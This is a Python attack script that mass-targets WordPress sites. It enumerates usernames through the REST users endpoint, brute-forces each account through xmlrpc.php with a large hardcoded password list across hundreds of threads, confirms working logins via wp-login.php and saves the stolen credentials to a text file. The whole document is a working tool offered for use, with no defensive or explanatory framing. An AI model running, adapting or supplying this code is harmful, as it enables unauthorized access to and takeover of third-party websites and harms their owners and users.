import requests, sys, re, time
from multiprocessing.dummy import Pool
from urllib3.util.retry import Retry
from requests.adapters import HTTPAdapter
from requests.exceptions import SSLError, ConnectionError
from http.client import RemoteDisconnected
import os

C = '\033[96m'
R = '\033[91m'
G = '\033[92m'
W = '\033[97m'
X = '\033[0m'

def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print("""
██████╗ ██████╗ ██╗   ██╗████████╗███████╗███████╗ ██████╗ ██████╗  ██████╗███████╗
██╔══██╗██╔══██╗██║   ██║╚══██╔══╝██╔════╝██╔════╝██╔═══██╗██╔══██╗██╔════╝██╔════╝
██████╔╝██████╔╝██║   ██║   ██║   █████╗  █████╗  ██║   ██║██████╔╝██║     █████╗  
██╔══██╗██╔══██╗██║   ██║   ██║   ██╔══╝  ██╔══╝  ██║   ██║██╔══██╗██║     ██╔══╝  
██████╔╝██║  ██║╚██████╔╝   ██║   ███████╗██║     ╚██████╔╝██║  ██║╚██████╗███████╗
╚═════╝ ╚═╝  ╚═╝ ╚═════╝    ╚═╝   ╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═╝ ╚═════╝╚══════╝
            ╔══════════════════════════════════════════════════╗
            ║      BRUTEFOCE XMLRPC BY INDRAMAYU XPLOITER      ║
            ╚══════════════════════════════════════════════════╝
    """)

banner()

requests.urllib3.disable_warnings()

def create_session():
    session = requests.Session()
    retries = Retry(total=5, backoff_factor=1, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retries)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    return session

try:
    file_name = input(f"{C}[*]{X} Enter Filename: ")
    target = [i.strip() for i in open(file_name, mode='r').readlines()]
except FileNotFoundError:
    exit(f"\n  [!] File '{file_name}' tidak ditemukan. Pastikan file list site tersedia dan coba lagi.")
except Exception as e:
    exit(f"\n  [!] Error: {str(e)}")

try:
    goroutines_input = input(f"{C}[*]{X} Enter Goroutines Count (Default: 350): ").strip()
    goroutines = int(goroutines_input) if goroutines_input else 350
except ValueError:
    goroutines = 350

try:
    timeout_input = input(f"{C}[*]{X} Enter Timeout (Default: 10s): ").strip()
    if timeout_input:
        timeout_clean = timeout_input.lower().replace('s', '').strip()
        timeout_val = int(float(timeout_clean))
    else:
        timeout_val = 10
except ValueError:
    timeout_val = 10

def URLdomain(site):
    if 'http://' not in site and 'https://' not in site:
        site = 'http://' + site
    if site[-1] != '/':
        site = site + '/'
    return site

headers = {
    'Connection': 'keep-alive',
    'Cache-Control': 'max-age=0',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Linux; Android 7.0; SM-G892A Build/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/60.0.3112.107 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
    'Accept-Encoding': 'gzip, deflate',
    'Accept-Language': 'en-US,en;q=0.9,fr;q=0.8',
    'referer': 'www.google.com'
}

def exploit(url):
    session = create_session()
    try:
        exploit_page = url + '/?rest_route=/wp/v2/users'
        exploit_1 = session.get(exploit_page, headers=headers, verify=False, timeout=timeout_val)
        if 'gravatar.com' in exploit_1.text:
            exploit = exploit_1.text
            usernames = re.findall('"name":"(.*?)"', exploit)
            for username in usernames:
                pas = [
                    username + username, username, username + '123', username + '@1234', 'admin', 'admin123',
                    'admin', 'admin123', 'admin1234', 'admin12345', 'admin123456',
                    'admin@123', 'admin@1234', 'admin@12345', 'adminadmin',
                    'adminadmin123', 'administrator', 'administrator1', 'administrator123',
                    'C9Ke$YA3%Z?SSHe#', 'C9Ke$YA3%Z?SSHe2',
                    '!QAZ2wsx', '!qaz@wsx', 'qweasdzxc', 'qwe!@#',
                    'asd!@#', 'zxc!@#', 'q1w2e3r4', 'q1w2e3r4t5',
                    'a1s2d3f4', 'abcd1234', 'abc123', 'abc12345',
                    'abcdef', 'abcdefg', 'asdf1234', 'zxcv1234', 'qwer1234',
                    'poiuytrewq', 'lkjhgfdsa', 'mnbvcxz',
                    'P@ssw0rd', 'P@ssw0rd1', 'P@ssw0rd123', 'P@ssw0rd!',
                    'P@ssw0rd@2024', 'P@ssw0rd#2025', 'p@ssword', 'p@ssw0rd',
                    'p@ssw0rd123', 'passw0rd', 'passw0rd!', 'passw0rd!@34',
                    'Adm1n', 'Adm1n123', 'Adm1n!', 'Adm1n@123',
                    '@dm1n', '@dm1n123', '@dm1n2024',
                    'R00t', 'R00t123', 'R00t@123', 'Root@2024!', 'Root#2025!',
                    'Root!Admin', 'RootAcc#2023!',
                    'S3cur1ty', 'S3cur1ty123', 'S3cur3!', 'S3cur3Adm!n',
                    'L3tm31n', 'L3tm31n!', 'L3tm31n123',
                    'W3lc0m3', 'W3lc0m3!', 'W3lc0me@2024!',
                    'Ch4ng3M3', 'Ch4ng3M3!', 'T3st@123',
                    'Adm!n$ecure123', 'Adm1n$tr0ng!',
                    'P@ssw0rd!', 'Admin@123', 'Admin@2024#', 'Admin@2025#',
                    'Admin#2024!', 'Admin!2023', 'Admin#321', 'AdminSecure!23',
                    'Password@2023', 'Password@2024#', 'Password@2025#',
                    'Welcome@2024', 'Welcome@2025!', 'Welcome#2024',
                    'Qwerty@123', 'Qwerty@456', 'Qwerty@1234!', 'Qwerty#2024!',
                    'Secur3Pass!', 'Secure1!', 'Secure@2024!', 'Secure#2025!',
                    'ChangeMe@123', 'Ch@ngeMe!', 'ChangeMe@1234',
                    'User123!', 'Test@Password1', 'Pa$$w0rd!',
                    'Sup3rS3cure2023', 'G00gle2023', 'google123', 'yahoo123',
                    '123ABCdef', 'password999', 'password@123', 'password@1234',
                    'password@12345', 'password1234', 'password12345',
                    'password2023', 'password2024', 'password2025',
                    'easy2guess', '123456abc', 'mypassword', 'mypassword1',
                    'love123', 'hello123', 'freedom123', 'trustno1',
                    'letmein', 'letmein1', 'letmein12', 'letmein123',
                    'letmein1234', 'opensesame', 'welcome', 'welcome1',
                    'welcome12', 'welcome123', 'welcome1234', 'welcome@123',
                    'welcome@1234', 'login', 'login1', 'login12', 'login123',
                    'login1234', 'login@123', 'master', 'master1', 'master12',
                    'master123', 'master1234', 'master@123', 'master@1234',
                    'monkey', 'monkey1', 'monkey12', 'monkey123', 'monkey1234',
                    'dragon', 'dragon123', 'dragon1234', 'princess', 'sunshine',
                    '123admin', '1q2w3e4r', 'info',
                    'PolmanJago&24', 'PolmanJago24', 'PolmanJago', 'polmanjago',
                    'polmanjago24', 'PolmanJago&2024', 'PolmanJago2024!',
                    'Polman2024', 'Polman2024!', 'Polman123', 'polman@123',
                    'superadmin', 'superadmin123', 'webmaster', 'webmaster123',
                    'manager', 'manager123', 'editor', 'editor123',
                    'author', 'author123', 'contributor', 'contributor123',
                    'subscriber', 'subscriber123', 'support', 'support123',
                    'helpdesk', 'helpdesk123', 'billing', 'billing123',
                    'sales', 'sales123', 'marketing', 'marketing123',
                    'hr', 'hr123', 'finance', 'finance123',
                    'itadmin', 'itadmin123', 'sysadmin', 'sysadmin123',
                    'netadmin', 'netadmin123', 'dbadmin', 'dbadmin123',
                    'devops', 'devops123', 'developer', 'developer123',
                    'programmer', 'programmer123', 'coder', 'coder123',
                    'hacker', 'hacker123', 'security', 'security123',
                    'audit', 'audit123', 'backup', 'backup123',
                    'operator', 'operator123', 'moderator', 'moderator123',
                    'superuser', 'superuser123', 'poweruser', 'poweruser123',
                    'mainuser', 'mainuser123', 'chief', 'chief123',
                ]
                for password in pas:
                    try:
                        post_load = session.post(url + '/xmlrpc.php',
                                                 data="<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>" + username + "</value></param><param><value>" + password + "</value></param></params></methodCall>",
                                                 headers=headers, verify=False, timeout=timeout_val * 3)
                        if 'blogName' in post_load.content.decode():
                            print(f"{G}[SUCCEESFUL]{X} {W}{url}|{username}|{password}{X}")
                            check_log(url, username, password)
                        else:
                            print(f"{C}[TRY-XMLRPC]{X} {W}{url}|{username}|{password}{X}")
                    except (RemoteDisconnected, ConnectionError, SSLError) as e:
                        time.sleep(2)
                    except Exception:
                        pass
        else:
            print(f"{R}[NOT-XMLRPC]{X} {W}{url}{X}")
    except Exception:
        print(f"{R}[ERROR-SITE]{X} {W}{url}{X}")

def check_log(url, user, password):
    session = create_session()
    try:
        post = {'log': user, 'pwd': password, 'wp-submit': 'Log In', 'redirect_to': url + '/wp-admin/', 'testcookie': '1'}
        login = session.post(url + '/wp-login.php', data=post, headers=headers, timeout=timeout_val * 2)
        check = session.get(url + '/wp-admin', headers=headers, timeout=timeout_val * 2)
        if 'profile.php' in check.content.decode():
            with open('Rid-LoginSukses.txt', 'a') as f:
                f.write(url + '/wp-login.php' + '|' + user + '|' + password + '\n')
        else:
            with open('Rid-LoginGagal.txt', 'a') as f:
                f.write(url + '/wp-login.php#' + user + '\n')
    except Exception:
        pass

mp = Pool(goroutines)
mp.map(exploit, target)
mp.close()
mp.join()
